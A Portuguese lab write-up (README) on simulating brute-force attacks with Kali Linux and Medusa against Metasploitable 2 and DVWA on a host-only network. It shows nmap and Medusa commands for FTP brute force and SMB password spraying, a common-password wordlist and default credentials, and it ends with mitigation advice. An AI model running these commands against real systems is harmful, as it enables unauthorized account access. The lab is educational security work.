# Simulacao-de-Ataques-Brute-Force-com-Kali-Linux-e-Medusa

# 🔐 Simulação de Ataques Brute Force com Kali Linux e Medusa

## 📌 Sobre o Projeto
Este projeto tem como objetivo simular ataques de força bruta em um ambiente controlado, utilizando máquinas virtuais vulneráveis. A proposta é entender como esses ataques funcionam na prática, identificar vulnerabilidades e propor medidas de mitigação.

---

## 🎯 Objetivos
- Compreender ataques de força bruta em diferentes serviços
- Utilizar ferramentas de segurança ofensiva em ambiente controlado
- Identificar vulnerabilidades comuns
- Propor soluções de mitigação
- Documentar o processo de forma clara e estruturada

---

## ⚙️ Ambiente Utilizado

| Componente        | Função                      |
|------------------|----------------------------|
| Kali Linux       | Máquina atacante           |
| Metasploitable 2 | Máquina vulnerável         |
| DVWA             | Aplicação web vulnerável   |
| VirtualBox       | Virtualização              |

### 🌐 Configuração de Rede
- Tipo: Host-Only Adapter  
- As máquinas foram configuradas para se comunicarem dentro da mesma rede interna  

---

## 🔍 Reconhecimento

Foi realizado um scan utilizando Nmap para identificar serviços ativos na máquina alvo.

### Comando utilizado:
```bash
nmap -sV 192.168.X.X
```
---

## Serviços identificados:
FTP (porta 21)
HTTP (porta 80)
SMB (porta 445)

Foi criada uma wordlist simples contendo senhas comuns para simulação do ataque:

123456
admin
password
toor
1234
msfadmin
admin123

## 💣 Ataques Realizados

### 1. Ataque de Força Bruta em FTP

Foi utilizado o Medusa para realizar múltiplas tentativas de login no serviço FTP.

### Comando:

medusa -h 192.168.X.X -u msfadmin -P wordlists/senhas.txt -M ftp

### Resultado:

A senha foi descoberta com sucesso, evidenciando que o serviço aceita múltiplas tentativas sem bloqueio.

### 2. Ataque em Login Web (DVWA)

A aplicação DVWA foi utilizada para simular ataques de login via formulário web.

Acesso:

http://192.168.X.X/dvwa

Credenciais padrão:

admin / password

Resultado:

O sistema demonstrou vulnerabilidade a tentativas repetidas de login, sem mecanismos de proteção.

### 3. Ataque SMB (Password Spraying)

Foi realizado um ataque de password spraying utilizando múltiplos usuários e uma lista de senhas.

Arquivo de usuários:

msfadmin

admin

user

Comando:

medusa -h 192.168.X.X -U users.txt -P senhas.txt -M smbnt

Resultado:

Foi possível identificar usuários com senhas fracas, comprometendo o acesso ao sistema.

## ✅ Validação de Acesso

Após a descoberta das credenciais, foi realizado login manual para validação:
```bash
ftp 192.168.X.X
```
Resultado: acesso confirmado com sucesso.

## 🚀 Conclusão

A realização deste laboratório permitiu compreender, na prática, como ataques de força bruta exploram sistemas com autenticação fraca ou sem mecanismos de proteção.

Além disso, reforça a importância de boas práticas de segurança, como:

Uso de senhas seguras

Monitoramento de acessos

Implementação de controles de autenticação
